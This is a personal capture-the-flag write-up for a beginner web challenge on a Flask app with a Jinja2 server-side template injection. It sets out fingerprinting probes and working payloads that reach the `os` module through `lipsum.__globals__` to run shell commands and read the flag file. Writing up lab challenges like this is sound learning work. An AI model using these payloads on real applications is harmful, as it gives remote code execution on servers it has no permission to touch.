# SSTI1

## Metadata

- Platform: CyLab Academy
- Link: https://learn.cylabacademy.org/library/<id>  <!-- TODO: paste the exact /library/<id> from the address bar -->
- Learning Path: none (Challenge Library)
- Category: web
- Difficulty: Easy
- Status: Solved
- Started: 2026-12-02 23:11
- Completed: 2026-12-02 23:32
- Re-solve: due 2026-12-09 (F-track, hint level 3)
- Files: instance over HTTP (Flask app), tested in Burp Repeater
- Skills Learned: fingerprint a template engine, confirm SSTI, reach `os` via a global's `__globals__`, RCE to read a file

## Problem Summary

A Flask web app echoes the `content` POST parameter back inside an `<h1>`. The
input is placed into a server-side template, so it is evaluated by Jinja2 (SSTI).
Goal: run code on the server and read the flag file.

## My Guess

- I think it's ___ because ___
- Was I right?

## First Observations

- `Server: Werkzeug/3.0.3 Python/3.12.3` → Flask (Python), default engine Jinja2.
- `/` returns 307 → `/announce`; the form posts to `/announce`.
- `content=ls` → page shows literal `ls` inside `<h1>` (input is reflected).

## What I Did

- **Thought:** I think ___ because ___
  - **Tried:** I did ___
  - **Result:** I saw ___

## Key Idea

The app builds a template from user input, so Jinja2 evaluates anything in `{{ }}`.
`ls` came back literal, but `{{ls}}` rendered empty (an undefined variable), which
confirms evaluation. From there, reach the `os` module through the `__globals__`
of any in-scope Jinja global (`lipsum`), then run shell commands.

## Solution Walkthrough

Safe to rerun against a fresh instance (`content=` POST param on `/announce`):

1. Confirm reflection: `ls` → shows `ls`.
2. Confirm evaluation: `{{ls}}` → empty (undefined variable, so it was evaluated).
3. (optional) `{{ config }}` → dumps Flask config; no flag here, ruled out.
4. Reach Python: `{{ ''.__class__ }}` → `<class 'str'>`.
5. List files: `{{ lipsum.__globals__['os'].popen('ls').read() }}` → `app.py`, `flag`, ...
6. Read the flag: `{{ lipsum.__globals__['os'].popen('cat flag').read() }}`.

## Commands Or Script

```
content={{ lipsum.__globals__['os'].popen('ls').read() }}
content={{ lipsum.__globals__['os'].popen('cat flag').read() }}
```

## Flag

`academy{s4rv3r_s1d3_...}` (redacted: public repo)

## Lessons Learned

- Fingerprint first: server header → framework → template engine. The `{{7*7}}`
  (=49) and `{{7*'7'}}` (=7777777) probes identify Jinja2 even without the header.
- In a Jinja2 sandbox, reach `os` by taking the `__globals__` off any function in
  scope (`lipsum`, `cycler.__init__`). Shorter and more reliable than the
  `__subclasses__()` climb.
- `ls` as literal text vs `{{ls}}` as empty is the evaluation tell.
- Kit: add tplmap; keep the PortSwigger SSTI cheat sheet offline.

## Follow-Up

- Re-solve cold on 2026-12-09: rebuild the payload from scratch, no search.
- Topic note: [notes/web.md § Server-Side Template Injection](../../../../notes/web.md#server-side-template-injection-ssti)
  — fingerprint table, the ladder, and which `__globals__`/`__subclasses__` form to use when.
